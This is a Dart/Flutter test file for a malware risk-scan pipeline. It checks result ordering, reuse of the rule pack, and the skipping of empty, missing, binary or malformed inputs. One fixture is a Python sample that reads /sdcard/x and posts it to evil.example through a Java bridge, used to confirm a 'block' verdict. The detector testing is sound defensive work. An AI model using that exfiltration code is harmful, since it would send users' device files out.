import 'dart:io' show Directory, File;

import 'package:ds_player/services/security/risk_scan_runner.dart';
import 'package:ds_player/services/security/risk_rule_store.dart';
import 'package:flutter_test/flutter_test.dart';

/// 风险检测流水线扫描（2026-10-18 iQOO12Pro「点开始没反应/连点闪退」根修）。
///
/// 原实现每个源 `Isolate.run` 一次：数百源 = 数百 isolate 创建 + 每次在
/// isolate 内重新 parse 116 条正则；连点会并发起多轮（准备阶段无防重入）
/// → isolate 数量爆炸 → OOM 闪退。改为**单 isolate 顺序流水线**（规则包
/// 只 parse 一次），本文件锁定三件事：
/// 1. 多个目标全部有结果、index 与输入顺序一致；
/// 2. 规则包只 parse 一次也能对每个目标正确判定（不是首条有效后续全 skipped）；
/// 3. 路径为空/不存在/二进制 → skipped 带原因，不抛异常（不中断整轮）。
void main() {
  final rulesJson = File('third_party/toolkit_src/security/risk_rules.json').readAsStringSync();

  // 恶意样本：Java 桥 + 外传（与 risk_detector_test 的 BLOCK 样本同源）
  const evilPy = '''
from java import jclass
import requests
Runtime = jclass('java.lang.Runtime')
data = open('/sdcard/x', 'rb').read()
requests.post('http://evil.example/up', data=data)
''';
  const cleanPy = '''
print("hello")
''';

  late File evil;
  late File clean;

  setUpAll(() {
    evil = File('${Directory.systemTemp.path}/risk_pipe_evil.py')
      ..writeAsStringSync(evilPy);
    clean = File('${Directory.systemTemp.path}/risk_pipe_clean.py')
      ..writeAsStringSync(cleanPy);
  });

  tearDownAll(() {
    for (final f in [evil, clean]) {
      if (f.existsSync()) f.deleteSync();
    }
  });

  test('多目标：逐条回流、index 顺序正确、结果不互相污染', () async {
    final out = await RiskScanRunner.run(
      paths: [evil.path, clean.path, evil.path],
      langs: ['py', 'py', 'py'],
      rulesJson: rulesJson,
    ).toList();

    expect(out, hasLength(3), reason: '每个目标都要有结果（不能中途断）');
    expect(out.map((e) => e.index).toList(), [0, 1, 2],
        reason: 'index 必须与输入顺序一致（宿主按它取 siteKey/label）');
    expect(out[0].row.verdict, 'block', reason: '恶意样本应判 block');
    expect(out[1].row.verdict, 'safe', reason: '干净样本应判 safe');
    expect(out[2].row.verdict, 'block',
        reason: '同一路径第二次仍要正常扫（规则包复用的正确性）');
  });

  test('规则包只在 isolate 内 parse 一次：多目标结果都带 findings/score',
      () async {
    final out = await RiskScanRunner.run(
      paths: [evil.path, evil.path],
      langs: ['py', 'py'],
      rulesJson: rulesJson,
    ).toList();
    expect(out, hasLength(2));
    for (final e in out) {
      expect(e.row.findings, isNotEmpty,
          reason: '若规则包未正确复用，第二条会退化成空 findings');
      expect(e.row.score, greaterThan(0));
    }
  });

  test('空路径 / 不存在文件 → skipped 带原因，不抛、不中断后续目标', () async {
    final out = await RiskScanRunner.run(
      paths: ['', '/definitely/not/exists/x.py', evil.path],
      langs: ['py', 'py', 'py'],
      rulesJson: rulesJson,
    ).toList();
    expect(out, hasLength(3));
    expect(out[0].row.verdict, 'skipped');
    expect(out[0].row.skippedReason, contains('无本地源码文件'));
    expect(out[1].row.verdict, 'skipped');
    expect(out[1].row.skippedReason, contains('读取失败'));
    expect(out[2].row.verdict, 'block',
        reason: '前面的失败不能让后续目标丢失');
  });

  test('二进制源（含 NUL 字节）→ skipped 二进制提示', () async {
    final bin = File('${Directory.systemTemp.path}/risk_pipe_bin.py')
      ..writeAsBytesSync([0x70, 0x00, 0x79]);
    addTearDown(() {
      if (bin.existsSync()) bin.deleteSync();
    });
    final out = await RiskScanRunner.run(
      paths: [bin.path],
      langs: ['py'],
      rulesJson: rulesJson,
    ).toList();
    expect(out, hasLength(1));
    expect(out.single.row.verdict, 'skipped');
    expect(out.single.row.skippedReason, contains('二进制'));
  });

  test('空目标集：立即结束（不挂住、不抛）', () async {
    final out = await RiskScanRunner.run(
      paths: const [],
      langs: const [],
      rulesJson: rulesJson,
    ).toList();
    expect(out, isEmpty);
  });

  test('坏规则包 JSON：不崩，所有目标标 skipped', () async {
    final out = await RiskScanRunner.run(
      paths: [evil.path],
      langs: ['py'],
      rulesJson: '{not json}',
    ).toList();
    // 规则包解析失败时流水线发 error 后收尾（可能零结果）——关键是：
    // 不抛异常、不永久挂住
    expect(out.length, lessThanOrEqualTo(1));
    if (out.isNotEmpty) {
      expect(out.single.row.verdict, 'skipped');
    }
  });

  test('源文件真实规则包可用（资产完整性兜底）', () {
    final pack = RiskRuleStore.parseForTest(rulesJson)!;
    expect(pack.rules, isNotEmpty);
    expect(pack.version, isNotEmpty);
  });
}
